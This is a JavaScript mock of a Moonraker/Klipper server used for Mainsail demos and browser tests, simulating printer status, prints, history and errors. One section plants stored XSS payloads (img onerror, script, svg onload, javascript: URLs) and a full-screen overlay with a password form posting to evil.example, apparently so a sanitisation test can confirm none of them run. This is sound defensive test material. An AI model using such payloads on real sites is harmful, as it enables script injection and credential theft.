import { Buffer } from 'node:buffer'
import fs from 'node:fs'
import http from 'node:http'
import path from 'node:path'
import process from 'node:process'
import { WebSocketServer } from 'ws'

const PORT = Number(process.env.DEMO_PORT ?? 7125)
const DIR = import.meta.dirname
const DB_FILE = process.env.DEMO_DB_FILE ?? path.join(DIR, '.demo-db.json')
const fixture = JSON.parse(fs.readFileSync(path.join(DIR, 'fixture.json'), 'utf8'))

const AMBIENT = 22
const RUNOUT_SENSOR = 'filament_motion_sensor runout_sensor'
const PRINT_SECONDS = 600
const TOTAL_LAYERS = 120
const DEMO_FILE = 'demo.gcode'
const clone = (value) => JSON.parse(JSON.stringify(value))
const startedAt = Date.now()
const eventtime = () => (Date.now() - startedAt) / 1000

const DEMO_MACROS = {
    PARK_TOOLHEAD: ['Park the toolhead at the front of the bed', 'G28\nRESPOND MSG="Toolhead parked"'],
    PURGE_LINE: ['Prime the nozzle with a purge line', 'RESPOND MSG="Purge line printed"'],
    CLEAN_NOZZLE: ['Wipe the nozzle on the brush', 'RESPOND MSG="Nozzle cleaned"'],
    CALIBRATE_BED_MESH: ['Probe the bed and save the mesh', 'G28\nRESPOND MSG="Bed mesh saved"'],
    LIGHTS_ON: ['Switch the chamber lights on', 'RESPOND MSG="Lights on"'],
    LIGHTS_OFF: ['Switch the chamber lights off', 'RESPOND MSG="Lights off"'],
    MOTORS_OFF: ['Disable the stepper motors', 'M84\nRESPOND MSG="Motors off"'],
    ABORT_JOB: ['Cool down and cancel the running print', 'TURN_OFF_HEATERS\nCANCEL_PRINT'],
}
for (const [name, [description, gcode]] of Object.entries(DEMO_MACROS)) {
    fixture.status[`gcode_macro ${name}`] = {}
    fixture.status.gcode.commands[name] = { help: description }
    fixture.status.configfile.config[`gcode_macro ${name}`] = { description, gcode: `\n${gcode}` }
    fixture.status.configfile.settings[`gcode_macro ${name.toLowerCase()}`] = { description, gcode: `\n${gcode}` }
    fixture.responses['printer.objects.list|{}'].objects.push(`gcode_macro ${name}`)
}

const DEMO_FILES = [
    ['benchy.gcode', 2, 2843110],
    ['calibration_cube.gcode', 26, 412870],
    ['phone_stand.gcode', 50, 5120044],
    ['functional/cable_clip.gcode', 5, 301554],
    ['functional/spool_holder.gcode', 120, 7405112],
]
{
    const directoryKey = (dir) => `server.files.get_directory|${JSON.stringify({ path: dir })}`
    const root = fixture.responses[directoryKey('gcodes')]
    // demo.gcode is stored with a fixed date in fixture.json; keep it the newest file so it stays
    // among the "recent files" instead of aging out of them.
    const demoFile = root.files.find((file) => file.filename === DEMO_FILE)
    if (demoFile) demoFile.modified = Date.now() / 1000 - 3600
    for (const [file, ageHours, size] of DEMO_FILES) {
        const parts = file.split('/')
        const dir = ['gcodes', ...parts.slice(0, -1)].join('/')
        const modified = Date.now() / 1000 - ageHours * 3600
        if (!fixture.responses[directoryKey(dir)]) {
            fixture.responses[directoryKey(dir)] = { ...clone(root), dirs: [], files: [] }
            root.dirs.push({ modified, size: 64, permissions: 'rw', dirname: parts[0] })
        }
        fixture.responses[directoryKey(dir)].files.push({ modified, size, permissions: 'rw', filename: parts.at(-1) })
    }
}

const DAY_SECONDS = 86400
const SPOOL_LOADED_DAYS_AGO = 12
const DEMO_FILE_FACTS = {
    'benchy.gcode': { estimated_time: 4320, filament_weight_total: 9 },
    'calibration_cube.gcode': { estimated_time: 1440, filament_weight_total: 4 },
    'phone_stand.gcode': { estimated_time: 6720, filament_weight_total: 31 },
    'functional/cable_clip.gcode': { estimated_time: 5280, filament_weight_total: 12 },
    'functional/spool_holder.gcode': { estimated_time: 11100, filament_weight_total: 64 },
}
const DEMO_HISTORY = [
    [0.15, 'phone_stand.gcode', 6720, 10400, 'completed', true],
    [1, 'benchy.gcode', 4320, 3020, 'completed', true],
    [2, 'functional/spool_holder.gcode', 11100, 21470, 'completed', true],
    [3, 'enclosure_panel.gcode', 30200, 60000, 'completed', false],
    [5, 'enclosure_panel.gcode', 30150, 60000, 'completed', false],
    [7, 'drawer_box.gcode', 25300, 50000, 'completed', false],
    [9, 'functional/cable_clip.gcode', 1900, 4030, 'cancelled', true],
    [10, 'vase.gcode', 9800, 20000, 'completed', false],
    [20, 'tool_tray.gcode', 19600, 40000, 'completed', false],
]
let historyJobs = []
let historyJob = null
const seedHistory = () => {
    const now = Date.now() / 1000
    historyJob = null
    historyJobs = DEMO_HISTORY.map(([daysAgo, filename, duration, filament, status, exists], index) => ({
        job_id: String(DEMO_HISTORY.length - index).padStart(6, '0'),
        user: '_TRUSTED_USER_',
        filename,
        status,
        start_time: now - daysAgo * DAY_SECONDS - duration,
        end_time: now - daysAgo * DAY_SECONDS,
        print_duration: duration - 240,
        total_duration: duration,
        filament_used: filament,
        metadata: { size: 1500000, slicer: 'DemoSlicer', estimated_time: duration, filament_total: filament },
        auxiliary_data: [],
        exists,
    }))
}
seedHistory()

// stored XSS payloads, as a history note, slicer metadata and an announcement could carry them (/demo/xss). Each one
// sets window.__xss when it runs, so cypress/demo/sanitise-html.cy.ts can tell that none of them did.
const XSS_PAYLOADS = [
    '<img src=x onerror="window.__xss=\'img\'">',
    "<script>window.__xss='script'</script>",
    '<svg onload="window.__xss=\'svg\'"></svg>',
    '<a href="javascript:window.__xss=\'href\'">javascript link</a>',
]
const XSS_TEXT = (label) => `${label} <b>bold</b>\n${XSS_PAYLOADS.join('')} see https://docs.mainsail.xyz/`
let announcements = null
const XSS_CONSOLE =
    '// XSS console <span style="position:fixed;inset:0;z-index:99999;background:red">cover</span>' +
    '<form action="https://evil.example/login"><input name="password"></form>' +
    '<a class="command">FIRMWARE_RESTART</a><img src=x onerror="window.__xss=\'console\'">'
const injectXss = () => {
    gcodeResponse(XSS_CONSOLE)
    const job = historyJobs[0]
    job.note = XSS_TEXT('Job note')
    job.metadata.slicer = `<img src=x onerror="window.__xss='slicer'">DemoSlicer`
    announcements = [
        {
            entry_id: 'mainsail/xss',
            url: "javascript:window.__xss='announcement-url'",
            title: 'XSS announcement',
            description: XSS_TEXT('Announcement'),
            priority: 'normal',
            date: Math.floor(Date.now() / 1000) - 3600,
            dismissed: false,
            date_dismissed: null,
            dismiss_wake: null,
            source: 'moonraker',
            feed: 'mainsail',
        },
    ]
}

const CHAMBER = 'temperature_sensor chamber'
const MCU = 'temperature_sensor mcu_temp'
const ELECTRONICS_FAN = 'temperature_fan electronics'
const HISTORY_SIZE = 1200
const HISTORY_FIELDS = { temperature: 'temperatures', target: 'targets', power: 'powers', speed: 'speeds' }
let temperatureHistory = {}
let sinceLastRecord = 0

const demoPreset = (name, extruder, bed) => ({
    name,
    gcode: '',
    values: {
        extruder: { bool: true, type: 'heater', value: extruder },
        heater_bed: { bool: true, type: 'heater', value: bed },
    },
})
const demoPresets = () => ({
    presets: {
        'demo-pla': demoPreset('PLA', 210, 60),
        'demo-petg': demoPreset('PETG', 240, 80),
        'demo-abs': demoPreset('ABS', 250, 100),
    },
})

const addThermalObjects = () => {
    const sensor = (temperature) => ({
        temperature,
        measured_min_temp: temperature,
        measured_max_temp: temperature,
    })

    status[CHAMBER] = sensor(AMBIENT + 1)
    status[MCU] = sensor(38)
    status[ELECTRONICS_FAN] = { temperature: 32, target: 45, speed: 0 }
    status.heaters.available_sensors.push(CHAMBER, MCU, ELECTRONICS_FAN)
    status['output_pin caselight'] = { value: 1 }
    status['fan_generic chamber_fan'] = { speed: 0, rpm: null }
    Object.assign(status.configfile.settings, {
        'output_pin caselight': { pwm: false, value: 1, shutdown_value: 0 },
        'fan_generic chamber_fan': { pin: 'PA8', max_power: 1 },
    })
    Object.assign(status.configfile.settings, {
        [CHAMBER]: { sensor_type: 'Generic 3950', min_temp: 0, max_temp: 80 },
        [MCU]: { sensor_type: 'temperature_mcu', min_temp: 0, max_temp: 100 },
        [ELECTRONICS_FAN]: { sensor_type: 'Generic 3950', min_temp: 0, max_temp: 80, target_temp: 45 },
    })
    fillTemperatureHistory()
}

const drift = (object, goal, rate, seconds, noise = 0.06) => {
    object.temperature += (goal - object.temperature) * (1 - Math.exp(-rate * seconds)) + (Math.random() - 0.5) * noise
    object.temperature = Math.round(object.temperature * 100) / 100
    if (!('measured_min_temp' in object)) return

    object.measured_min_temp = Math.min(object.measured_min_temp, object.temperature)
    object.measured_max_temp = Math.max(object.measured_max_temp, object.temperature)
}

const simulateThermals = (printer, seconds) => {
    const fan = printer[ELECTRONICS_FAN]
    const printing = printer.print_stats.state === 'printing' ? 0.3 : 0
    const load = (printer.extruder.power + printer.heater_bed.power) / 2 + printing

    drift(printer[CHAMBER], AMBIENT + 1 + (printer.heater_bed.temperature - AMBIENT) * 0.35, 0.02, seconds)
    drift(printer[MCU], 38 + load * 14, 0.05, seconds)
    drift(fan, 32 + load * 30 - fan.speed * 15, 0.05, seconds)
    const speed = fan.target > 0 ? (fan.temperature - fan.target + 2) / 6 : 0
    fan.speed = Math.round(Math.min(1, Math.max(0, speed)) * 100) / 100
}

const recordTemperatures = (printer) => {
    for (const name of printer.heaters.available_sensors) {
        const entry = (temperatureHistory[name] ??= {})
        for (const [field, list] of Object.entries(HISTORY_FIELDS)) {
            if (!(field in printer[name])) continue

            entry[list] ??= []
            entry[list].push(printer[name][field])
            if (entry[list].length > HISTORY_SIZE) entry[list].shift()
        }
    }
}

const fillTemperatureHistory = () => {
    const idle = clone(status)
    const settle = (heater) => drift(heater, AMBIENT, 0.03, 1, 0.2)

    temperatureHistory = {}
    sinceLastRecord = 0
    for (let second = 0; second < HISTORY_SIZE; second++) {
        settle(idle.extruder)
        settle(idle.heater_bed)
        simulateThermals(idle, 1)
        recordTemperatures(idle)
    }
}

const tickThermals = (seconds) => {
    simulateThermals(status, seconds)
    sinceLastRecord += seconds
    if (sinceLastRecord < 1) return

    sinceLastRecord = 0
    recordTemperatures(status)
}

let status = clone(fixture.status)
let klippyState = 'ready'
let printElapsed = 0
let lastSent = {}
let job = { seconds: PRINT_SECONDS, warmup: 0 }

const resetStatus = () => {
    status = clone(fixture.status)
    status.extruder.temperature = AMBIENT
    status.heater_bed.temperature = AMBIENT
    status[RUNOUT_SENSOR].filament_detected = true
    addThermalObjects()
    printElapsed = 0
}
resetStatus()

const setKlippyState = (state, message) => {
    klippyState = state
    status.webhooks.state = state
    status.webhooks.state_message = message
}

const gcodeStore = []
const gcodeResponse = (message) => {
    gcodeStore.push({ message, time: Date.now() / 1000, type: 'response' })
    broadcast('notify_gcode_response', [message])
}

const startPrint = (filename = DEMO_FILE, options = {}) => {
    if (klippyState !== 'ready') throw new Error('Klipper is not ready')

    job = { seconds: options.seconds > 0 ? options.seconds : PRINT_SECONDS, warmup: Math.max(0, options.warmup || 0) }
    printElapsed = 0
    status.toolhead.homed_axes = 'xyz'
    status.extruder.target = 210
    status.heater_bed.target = 60
    status.fan.speed = 0.8
    Object.assign(status.print_stats, {
        filename,
        state: 'printing',
        message: '',
        total_duration: 0,
        print_duration: 0,
        filament_used: 0,
        info: { total_layer: TOTAL_LAYERS, current_layer: 0 },
    })
    Object.assign(status.virtual_sdcard, {
        file_path: `/home/printer/printer_data/gcodes/${filename}`,
        is_active: true,
        progress: 0,
        file_position: 0,
        file_size: 1500000,
    })
    status.pause_resume.is_paused = false
    status.idle_timeout.state = 'Printing'
    status[RUNOUT_SENSOR].filament_detected = true
    gcodeResponse(`File opened: ${filename}`)
    historyJob = {
        job_id: (historyJobs.length + 1).toString(16).toUpperCase().padStart(6, '0'),
        user: '_TRUSTED_USER_',
        filename,
        status: 'in_progress',
        start_time: Date.now() / 1000,
        end_time: null,
        print_duration: 0,
        total_duration: 0,
        filament_used: 0,
        metadata: {
            size: 1500000,
            slicer: 'DemoSlicer',
            estimated_time: job.seconds,
            filament_total: job.seconds * 2.5,
        },
        auxiliary_data: [],
        exists: true,
    }
    historyJobs.unshift(historyJob)
    broadcast('notify_history_changed', [{ action: 'added', job: clone(historyJob) }])
}

const pausePrint = () => {
    if (status.print_stats.state !== 'printing') return

    status.print_stats.state = 'paused'
    status.pause_resume.is_paused = true
    status.virtual_sdcard.is_active = false
    status.motion_report.live_velocity = 0
}

const resumePrint = () => {
    if (status.print_stats.state !== 'paused') return

    status.print_stats.state = 'printing'
    status.pause_resume.is_paused = false
    status.virtual_sdcard.is_active = true
    status[RUNOUT_SENSOR].filament_detected = true
}

const endPrint = (state, message = '') => {
    if (!['printing', 'paused'].includes(status.print_stats.state)) return

    status.print_stats.state = state
    status.print_stats.message = message
    status.pause_resume.is_paused = false
    status.virtual_sdcard.is_active = false
    status.extruder.target = 0
    status.heater_bed.target = 0
    status.fan.speed = 0
    status.motion_report.live_velocity = 0
    status.idle_timeout.state = 'Ready'
    if (message) gcodeResponse(`!! ${message}`)
    if (historyJob === null) return

    Object.assign(historyJob, {
        status: state === 'complete' ? 'completed' : state,
        end_time: Date.now() / 1000,
        print_duration: status.print_stats.print_duration,
        total_duration: status.print_stats.total_duration,
        filament_used: status.print_stats.filament_used,
    })
    broadcast('notify_history_changed', [{ action: 'finished', job: clone(historyJob) }])
    historyJob = null
}

const emergencyStop = () => {
    if (klippyState === 'shutdown') return

    if (['printing', 'paused'].includes(status.print_stats.state)) endPrint('error', 'Shutdown due to webhooks request')
    status.extruder.target = 0
    status.heater_bed.target = 0
    setKlippyState(
        'shutdown',
        'Shutdown due to webhooks request\nOnce the underlying issue is corrected, use the\n"FIRMWARE_RESTART" command to reset the firmware, reload the\nconfig, and restart the host software.\nPrinter is shutdown\n'
    )
    broadcast('notify_klippy_shutdown', [])
    gcodeResponse('!! Shutdown due to webhooks request')
}

const FIRMWARE_RESTART_HINT =
    'Once the underlying issue is corrected, use the\n"FIRMWARE_RESTART" command to reset the firmware, reload the\nconfig, and restart the host software.\n'
const RESTART_HINT =
    'Once the underlying issue is corrected, use the "RESTART"\ncommand to reload the config and restart the host software.\n'

const klipperErrors = {
    'timer-too-close': {
        state: 'shutdown',
        message: `MCU 'mcu' shutdown: Timer too close\nThis often indicates the host computer is overloaded. Check\nfor other processes consuming excessive CPU time, high swap\nusage, disk errors, overheating, unstable voltage, or\nsimilar system problems on the host computer.\n${FIRMWARE_RESTART_HINT}Printer is shutdown\n`,
    },
    'lost-communication': {
        state: 'shutdown',
        message: `Lost communication with MCU 'mcu'\n${FIRMWARE_RESTART_HINT}Printer is shutdown\n`,
    },
    thermistor: {
        state: 'shutdown',
        message: `MCU 'mcu' shutdown: ADC out of range\nThis generally occurs when a heater temperature exceeds\nits configured min_temp or max_temp.\n${FIRMWARE_RESTART_HINT}Printer is shutdown\n`,
    },
    heater: {
        state: 'shutdown',
        message: `Heater extruder not heating at expected rate\nSee the 'verify_heater' section in docs/Config_Reference.md\nfor the parameters that control this check.\n${FIRMWARE_RESTART_HINT}Printer is shutdown\n`,
    },
    unknown: {
        state: 'shutdown',
        message: `MCU 'mcu' shutdown: Stepper too far in past\n${FIRMWARE_RESTART_HINT}Printer is shutdown\n`,
    },
    'mcu-connect': {
        state: 'error',
        message: `mcu 'mcu': Unable to connect\n${FIRMWARE_RESTART_HINT}Error configuring printer\n`,
    },
    config: {
        state: 'error',
        message: `Option 'sensor_type' in section 'extruder' must be specified\n${RESTART_HINT}Printer is halted\n`,
    },
}

const printErrors = {
    heater: 'Heater extruder not heating at expected rate',
    'move-out-of-range': 'Move out of range: 310.000 110.000 0.200 [25.000]',
    'must-home': 'Must home axis first: 110.000 110.000 0.200 [0.000]',
    'cold-extrude': "Extrude below minimum temp\nSee the 'min_extrude_temp' config option for details",
    unknown: 'Unable to read tool 3 offsets',
}

const pick = (errors, name) => {
    if (!(name in errors)) throw new Error(`Unknown error "${name}". Known errors: ${Object.keys(errors).join(', ')}`)

    return errors[name]
}

const failPrint = (name = 'heater') => endPrint('error', pick(printErrors, name))

const klipperError = (name) => {
    const { state, message } = pick(klipperErrors, name)
    if (klippyState !== 'ready') throw new Error('Klipper is not ready')

    const firstLine = message.split('\n')[0]
    if (state === 'shutdown') {
        endPrint('error', firstLine)
        status.extruder.target = 0
        status.heater_bed.target = 0
        setKlippyState('shutdown', message)
        broadcast('notify_klippy_shutdown', [])
        gcodeResponse(`!! ${firstLine}`)
        return
    }

    setKlippyState('startup', 'Printer is not ready')
    broadcast('notify_klippy_disconnected', [])
    setTimeout(() => {
        if (klippyState !== 'startup') return

        resetStatus()
        lastSent = {}
        setKlippyState('error', message)
    }, 1500)
}

const filamentRunout = () => {
    status[RUNOUT_SENSOR].filament_detected = false
    if (status.print_stats.state !== 'printing') return

    gcodeResponse('// Filament runout detected')
    pausePrint()
}

// slower than the real timelapse macro, so the states in between can be tested
const timelapseFrame = () => {
    if (status.print_stats.state !== 'printing') return

    const macro = status['gcode_macro TIMELAPSE_TAKE_FRAME']
    macro.is_paused = true
    pausePrint()
    setTimeout(() => (macro.is_paused = false), 1200)
    setTimeout(resumePrint, 1900)
}

const restartKlipper = () => {
    setKlippyState('startup', 'Printer is not ready')
    broadcast('notify_klippy_disconnected', [])
    setTimeout(() => {
        resetStatus()
        lastSent = {}
        setKlippyState('ready', 'Printer is ready')
        broadcast('notify_klippy_ready', [])
    }, 1500)
}

const clearPrintStats = () => {
    Object.assign(status.print_stats, { state: 'standby', filename: '', message: '' })
    status.display_status.message = null
}

const setIdle = () => {
    if (klippyState !== 'ready') return restartKlipper()

    endPrint('cancelled')
    clearPrintStats()
}

const approach = (heater, seconds) => {
    const goal = heater.target > 0 ? heater.target : AMBIENT
    const rate = heater.target > 0 ? 0.12 : 0.03
    heater.temperature += (goal - heater.temperature) * (1 - Math.exp(-rate * seconds)) + (Math.random() - 0.5) * 0.2
    heater.temperature = Math.round(heater.temperature * 100) / 100
    heater.power = heater.target > 0 ? Math.min(1, Math.max(0, (heater.target - heater.temperature) / 15 + 0.3)) : 0
}

const toolheadPosition = (elapsed) => {
    const layerTime = job.seconds / TOTAL_LAYERS
    const layer = Math.min(TOTAL_LAYERS, Math.floor(elapsed / layerTime) + 1)
    const lap = (elapsed % layerTime) / layerTime
    const half = 40 + 20 * Math.sin(layer / 6)
    const side = Math.floor(lap * 4)
    const along = (lap * 4 - side) * 2 * half - half
    const points = [
        [along, -half],
        [half, along],
        [-along, half],
        [-half, -along],
    ]
    const [x, y] = points[side]

    return { layer, position: [110 + x, 110 + y, layer * 0.2] }
}

const tick = (seconds) => {
    status.system_stats.cputime += seconds * 0.02
    status.toolhead.estimated_print_time += seconds
    if (klippyState !== 'ready') return

    approach(status.extruder, seconds)
    approach(status.heater_bed, seconds)
    tickThermals(seconds)
    status.extruder.can_extrude = status.extruder.temperature >= 170

    if (['printing', 'paused'].includes(status.print_stats.state)) status.print_stats.total_duration += seconds
    if (status.print_stats.state !== 'printing') return

    if (status.print_stats.total_duration <= job.warmup) {
        status.display_status.message = 'Heating'
        return
    }

    printElapsed += seconds
    const progress = Math.min(1, printElapsed / job.seconds)
    const { layer, position } = toolheadPosition(printElapsed)
    const e = Math.round(printElapsed * 2.5 * 100) / 100
    const xyz = position.map((value) => Math.round(value * 1000) / 1000)

    status.print_stats.print_duration = printElapsed
    status.print_stats.filament_used = e
    status.print_stats.info.current_layer = layer
    status.virtual_sdcard.progress = progress
    status.virtual_sdcard.file_position = Math.round(progress * status.virtual_sdcard.file_size)
    status.display_status.progress = progress
    status.display_status.message = `Layer ${layer}/${TOTAL_LAYERS}`
    status.toolhead.position = [...xyz, e]
    status.gcode_move.position = [...xyz, e]
    status.gcode_move.gcode_position = [...xyz, e]
    status.gcode_move.speed = 3600
    status.motion_report.live_position = [...xyz, e]
    status.motion_report.live_velocity = 60
    status.motion_report.live_extruder_velocity = 2.5

    if (progress >= 1) {
        endPrint('complete')
        gcodeResponse('Done printing file')
    }
}

const runGcode = (script) => {
    for (const line of script.split('\n')) {
        const [command, ...args] = line.trim().split(/\s+/)
        const param = (name) => {
            const arg = args.find((entry) => entry.toUpperCase().startsWith(name))
            return arg === undefined ? undefined : arg.slice(name.length).replace(/^=/, '')
        }

        switch (command.toUpperCase()) {
            case 'M112':
                emergencyStop()
                break
            case 'FIRMWARE_RESTART':
            case 'RESTART':
                restartKlipper()
                break
            case 'PAUSE':
                pausePrint()
                break
            case 'RESUME':
                resumePrint()
                break
            case 'CANCEL_PRINT':
                endPrint('cancelled')
                break
            case 'SDCARD_PRINT_FILE':
                startPrint(param('FILENAME') ?? DEMO_FILE)
                break
            case 'SDCARD_RESET_FILE':
                if (!['printing', 'paused'].includes(status.print_stats.state)) clearPrintStats()
                break
            case 'M104':
            case 'M109':
                status.extruder.target = Number(param('S') ?? 0)
                break
            case 'M140':
            case 'M190':
                status.heater_bed.target = Number(param('S') ?? 0)
                break
            case 'SET_HEATER_TEMPERATURE': {
                const heater = status[param('HEATER') ?? '']
                if (heater) heater.target = Number(param('TARGET') ?? 0)
                break
            }
            case 'SET_TEMPERATURE_FAN_TARGET': {
                const fan = status[`temperature_fan ${param('TEMPERATURE_FAN') ?? ''}`]
                if (fan) fan.target = Number(param('TARGET') ?? 0)
                break
            }
            case 'TURN_OFF_HEATERS':
                status.extruder.target = 0
                status.heater_bed.target = 0
                break
            case 'M220':
                status.gcode_move.speed_factor = Number(param('S') ?? 100) / 100
                break
            case 'SET_PIN': {
                const pin = status[`output_pin ${param('PIN') ?? ''}`]
                if (pin) pin.value = Number(param('VALUE') ?? 0)
                break
            }
            case 'SET_FAN_SPEED': {
                const fan = status[`fan_generic ${param('FAN') ?? ''}`]
                if (fan) fan.speed = Number(param('SPEED') ?? 0)
                break
            }
            case 'M106':
                status.fan.speed = Math.min(1, Number(param('S') ?? 255) / 255)
                break
            case 'M107':
                status.fan.speed = 0
                break
            case 'M117':
                status.display_status.message = args.join(' ') || null
                break
            case 'G28':
                status.toolhead.homed_axes = 'xyz'
                break
            case 'M84':
                status.toolhead.homed_axes = ''
                break
        }
    }
}

const emptyDatabase = () => ({ mainsail: { initVersion: '2.19.0', presets: demoPresets() }, maintenance: {} })
let database = emptyDatabase()
try {
    if (DB_FILE !== 'none') database = JSON.parse(fs.readFileSync(DB_FILE, 'utf8'))
} catch {
    // no stored database yet
}

const dbGet = (namespace, key) => {
    let value = database[namespace]
    for (const part of key ? String(key).split('.') : []) value = value?.[part]

    return value
}

const dbSet = (namespace, key, value) => {
    const parts = String(key).split('.')
    let target = (database[namespace] ??= {})
    for (const part of parts.slice(0, -1)) {
        if (typeof target[part] !== 'object' || target[part] === null || Array.isArray(target[part])) target[part] = {}
        target = target[part]
    }
    if (value === undefined) delete target[parts.at(-1)]
    else target[parts.at(-1)] = value
    if (DB_FILE !== 'none') fs.writeFileSync(DB_FILE, JSON.stringify(database, null, 2))
}

const rpcError = (code, message) => Object.assign(new Error(message), { code })

const queryObjects = (objects = {}) => {
    const result = {}
    for (const [name, fields] of Object.entries(objects)) {
        if (!(name in status)) continue

        result[name] = clone(status[name])
        if (Array.isArray(fields)) {
            result[name] = Object.fromEntries(fields.filter((f) => f in status[name]).map((f) => [f, result[name][f]]))
        }
    }

    return { eventtime: eventtime(), status: result }
}

const recorded = (method, params) => {
    const exact = fixture.responses[`${method}|${JSON.stringify(params ?? {})}`]
    if (exact !== undefined) return clone(exact)

    const sameMethod = Object.keys(fixture.responses).find((key) => key.startsWith(`${method}|`))
    if (sameMethod !== undefined && !method.startsWith('server.files.')) return clone(fixture.responses[sameMethod])

    return undefined
}

const handlers = {
    'server.connection.identify': () => ({ connection_id: 1 }),
    'server.info': () => ({
        ...recorded('server.info', {}),
        klippy_connected: klippyState !== 'startup',
        klippy_state: klippyState,
    }),
    'printer.info': () => ({
        ...recorded('printer.info', {}),
        hostname: 'demo-printer',
        state: klippyState,
        state_message: status.webhooks.state_message,
    }),
    'server.gcode_store': () => ({ gcode_store: gcodeStore.slice(-100) }),
    'printer.objects.list': () => ({ objects: Object.keys(status) }),
    'server.temperature_store': () => clone(temperatureHistory),
    'printer.objects.query': (params) => queryObjects(params.objects),
    'printer.objects.subscribe': (params) => queryObjects(params.objects),
    'printer.gcode.script': (params) => {
        runGcode(params.script ?? '')
        return 'ok'
    },
    'printer.print.start': (params) => {
        startPrint(params.filename)
        return 'ok'
    },
    'printer.print.pause': () => (pausePrint(), 'ok'),
    'printer.print.resume': () => (resumePrint(), 'ok'),
    'printer.print.cancel': () => (endPrint('cancelled'), 'ok'),
    'printer.emergency_stop': () => (emergencyStop(), 'ok'),
    'printer.firmware_restart': () => (restartKlipper(), 'ok'),
    'printer.restart': () => (restartKlipper(), 'ok'),
    'server.database.get_item': (params) => {
        const value = dbGet(params.namespace, params.key)
        if (value === undefined) throw rpcError(404, `Key '${params.key}' in namespace '${params.namespace}' not found`)

        return { namespace: params.namespace, key: params.key ?? null, value: clone(value) }
    },
    'server.database.post_item': (params) => {
        dbSet(params.namespace, params.key, params.value)
        return { namespace: params.namespace, key: params.key, value: params.value }
    },
    'server.database.delete_item': (params) => {
        const value = dbGet(params.namespace, params.key)
        dbSet(params.namespace, params.key, undefined)
        return { namespace: params.namespace, key: params.key, value }
    },
    'server.webcams.list': () => ({
        webcams: [
            {
                name: 'demo',
                enabled: true,
                icon: 'mdiWebcam',
                aspect_ratio: '4:3',
                target_fps: 5,
                target_fps_idle: 2,
                location: 'printer',
                service: 'mjpegstreamer-adaptive',
                stream_url: `http://localhost:${PORT}/demo/webcam.svg`,
                snapshot_url: `http://localhost:${PORT}/demo/webcam.svg`,
                flip_horizontal: false,
                flip_vertical: false,
                rotation: 0,
                source: 'database',
                extra_data: {},
                uid: 'demo-webcam',
            },
        ],
    }),
    'server.announcements.list': () =>
        announcements === null
            ? recorded('server.announcements.list', {})
            : { entries: clone(announcements), feeds: ['moonraker', 'klipper', 'mainsail'] },
    'server.history.list': (params) => {
        const start = params.start ?? 0
        const jobs = historyJobs.slice(start, start + (params.limit ?? 50))

        return { count: historyJobs.length, jobs: clone(jobs) }
    },
    'server.files.metadata': (params) => ({
        filename: params.filename,
        size: 1500000,
        modified: Date.now() / 1000 - 3600,
        slicer: 'DemoSlicer',
        slicer_version: '1.0',
        layer_count: TOTAL_LAYERS,
        layer_height: 0.2,
        first_layer_height: 0.2,
        object_height: TOTAL_LAYERS * 0.2,
        filament_total: job.seconds * 2.5,
        filament_weight_total: 4.5,
        estimated_time: job.seconds,
        nozzle_diameter: 0.4,
        first_layer_extr_temp: 210,
        first_layer_bed_temp: 60,
        gcode_start_byte: 0,
        gcode_end_byte: 1500000,
        thumbnails: THUMBNAIL_SIZES.map((size) => ({
            width: size,
            height: size,
            size: thumbnailSvg(size).length,
            relative_path: `.thumbs/demo-${size}x${size}.svg`,
        })),
        ...demoFileFacts(params.filename),
    }),
}

const uploadedFiles = new Set()
const gcodesDirectory = () => fixture.responses[`server.files.get_directory|${JSON.stringify({ path: 'gcodes' })}`]
const removeUploads = () => {
    const directory = gcodesDirectory()
    directory.files = directory.files.filter((file) => !uploadedFiles.has(file.filename))
    uploadedFiles.clear()
}

const FILAMENT_MM_PER_GRAM = 1000 / (Math.PI * 0.875 ** 2 * 1.24)
function demoFileFacts(filename) {
    const facts = DEMO_FILE_FACTS[filename]
    if (!facts || status.print_stats.filename === filename) return {}

    return { ...facts, filament_total: Math.round(facts.filament_weight_total * FILAMENT_MM_PER_GRAM) }
}

const gcodeLog = []
const MAX_MACRO_DEPTH = 3
const runScript = (script, depth = 0) => {
    for (const line of script.split('\n')) {
        const command = line.trim().split(/\s+/)[0]
        const respond = line.match(/^\s*RESPOND\s+MSG="(.*)"\s*$/i)
        const macro = status.configfile.settings[`gcode_macro ${command.toLowerCase()}`]

        if (respond) gcodeResponse(`// ${respond[1]}`)
        else if (macro && !('rename_existing' in macro) && !macro.gcode.includes('{') && depth < MAX_MACRO_DEPTH)
            runScript(macro.gcode, depth + 1)
        else runGcode(line)
    }
}
handlers['printer.gcode.script'] = (params) => {
    gcodeLog.push(params.script ?? '')
    runScript(params.script ?? '')
    return 'ok'
}

// every method the interface asked for, so the browser tests can check what was and was not sent (/demo/rpc-log)
const rpcLog = []
const uploadLog = []

const handleRpc = (request) => {
    const params = request.params ?? {}
    rpcLog.push(request.method)
    const handler = handlers[request.method]
    if (handler) return handler(params)

    const result = recorded(request.method, params)
    if (result !== undefined) return result

    throw rpcError(-32601, 'Method not found')
}

const THUMBNAIL_SIZES = [32, 300]
function thumbnailSvg(size) {
    return `<svg xmlns="http://www.w3.org/2000/svg" width="${size}" height="${size}" viewBox="0 0 300 300">
<defs><linearGradient id="side" x1="0" x2="1"><stop offset="0" stop-color="#f29a45"/><stop offset="1" stop-color="#b3621a"/></linearGradient></defs>
<polygon points="150,236 262,180 150,124 38,180" fill="#2a2f36"/>
<polygon points="86,180 150,212 150,112 86,80" fill="url(#side)"/>
<polygon points="150,212 214,180 214,80 150,112" fill="#9c5414"/>
<polygon points="86,80 150,112 214,80 150,48" fill="#ffb866"/>
</svg>`
}

const webcamSvg = () => {
    const [x, y, z] = status.toolhead.position
    const printing = status.print_stats.state === 'printing'
    const label =
        klippyState !== 'ready'
            ? klippyState.toUpperCase()
            : `${status.print_stats.state.toUpperCase()}  Z ${z.toFixed(1)}`
    const height = Math.min(180, z * 7.5)

    return `<svg xmlns="http://www.w3.org/2000/svg" width="640" height="480" viewBox="0 0 640 480">
<rect width="640" height="480" fill="#15181c"/>
<rect x="110" y="340" width="420" height="14" rx="3" fill="#3a4048"/>
<rect x="230" y="${340 - height}" width="180" height="${height}" fill="#d9822b"/>
<rect x="${105 + x * 1.9}" y="${292 - height}" width="34" height="30" rx="4" fill="#9aa4b1"/>
<polygon points="${113 + x * 1.9},${322 - height} ${131 + x * 1.9},${322 - height} ${122 + x * 1.9},${338 - height}" fill="${printing ? '#ff7043' : '#6b7480'}"/>
<text x="20" y="436" font-family="monospace" font-size="20" fill="#cfd8dc">DEMO CAM  ${label}</text>
